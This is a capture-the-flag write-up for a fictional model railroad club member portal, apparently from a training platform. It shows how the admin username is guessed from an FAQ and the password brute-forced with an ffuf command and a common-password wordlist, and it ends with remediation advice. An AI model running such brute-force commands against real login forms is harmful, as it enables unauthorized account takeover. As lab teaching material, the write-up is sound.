# CTF Writeup: Halftrack (Combination)
**Platform:** WebverseLabs Pro  
**Difficulty:** Junior  
**Category:** Broken Authentication / Weak Credentials  

---

## Briefing Summary

Halftrack Model Railroad Club has run a member portal since 1998. The admin password was picked by club president Hollis Kerrigan in 1998 and never changed. The login form has no rate limit, making password brute force trivial.

---

## Reconnaissance

Browsing the site revealed two critical pages:

**Homepage:**
- Club name: Halftrack Model Railroad Club
- Founded: 1971
- Location: Coalridge, NY — VFW Post 3214
- PO Box 412

**Member Portal FAQ:**
- Username format: `firstinitial + lastname` (lowercase) — e.g. Hollis Kerrigan = `hkerrigan`
- No automated password reset — Rita resets manually at meets
- Officers were asked to pick stronger passwords during the 2014 redesign; "not all officers complied" — strongly implying Hollis didn't

**Login form error message:** `Incorrect username or password.` (generic — no username enumeration)

---

## Vulnerability Analysis

Two weaknesses combined:

**1. No rate limiting on the login form**  
The `/login` endpoint accepts unlimited POST requests with no throttling, CAPTCHA, or lockout. Any password wordlist can be tried without restriction.

**2. Weak, unchanged password from 1998**  
Hollis picked the password himself in 1998 and refused to change it on principle. Passwords from that era are overwhelmingly simple and appear in common password lists.

---

## Exploitation

### Step 1: Identify the username

From the FAQ: username format is `firstinitial + lastname`. Hollis Kerrigan = `hkerrigan`.

### Step 2: Brute-force the password with ffuf

```bash
ffuf -X POST \
  -u https://TARGET/login \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "username=hkerrigan&password=FUZZ" \
  -w SecLists/Passwords/Common-Credentials/10k-most-common.txt \
  -fr "Incorrect username or password."
```

**Key flags:**
- `-X POST` — POST request
- `-d` — form body with `FUZZ` in the password field
- `-fr` — filter out failed attempts by matching the error string
- Any unfiltered response = successful login

### Step 3: Result

```
password1    [Status: 302, Size: 725, Duration: 345ms]
```

The 302 redirect confirmed a successful login with `hkerrigan:password1`.

### Step 4: Login and flag

Logged in with the discovered credentials and retrieved the flag from the member portal dashboard.

---

## Impact

Any unauthenticated attacker can:
1. Derive the admin username from publicly visible FAQ information
2. Brute-force the password in seconds with a common wordlist
3. Gain full admin access to the member portal

---

## Remediation

1. **Enforce rate limiting** — block or slow requests after N failed attempts per IP
2. **Add account lockout** — lock accounts after repeated failures
3. **Require strong passwords** — enforce minimum length, complexity, and reject passwords on common lists
4. **Force password rotation** — especially for accounts unchanged since 1998
5. **Add MFA** — even a simple TOTP would prevent credential-only attacks

---

*Writeup by Amit | WebverseLabs Pro CTF Series*
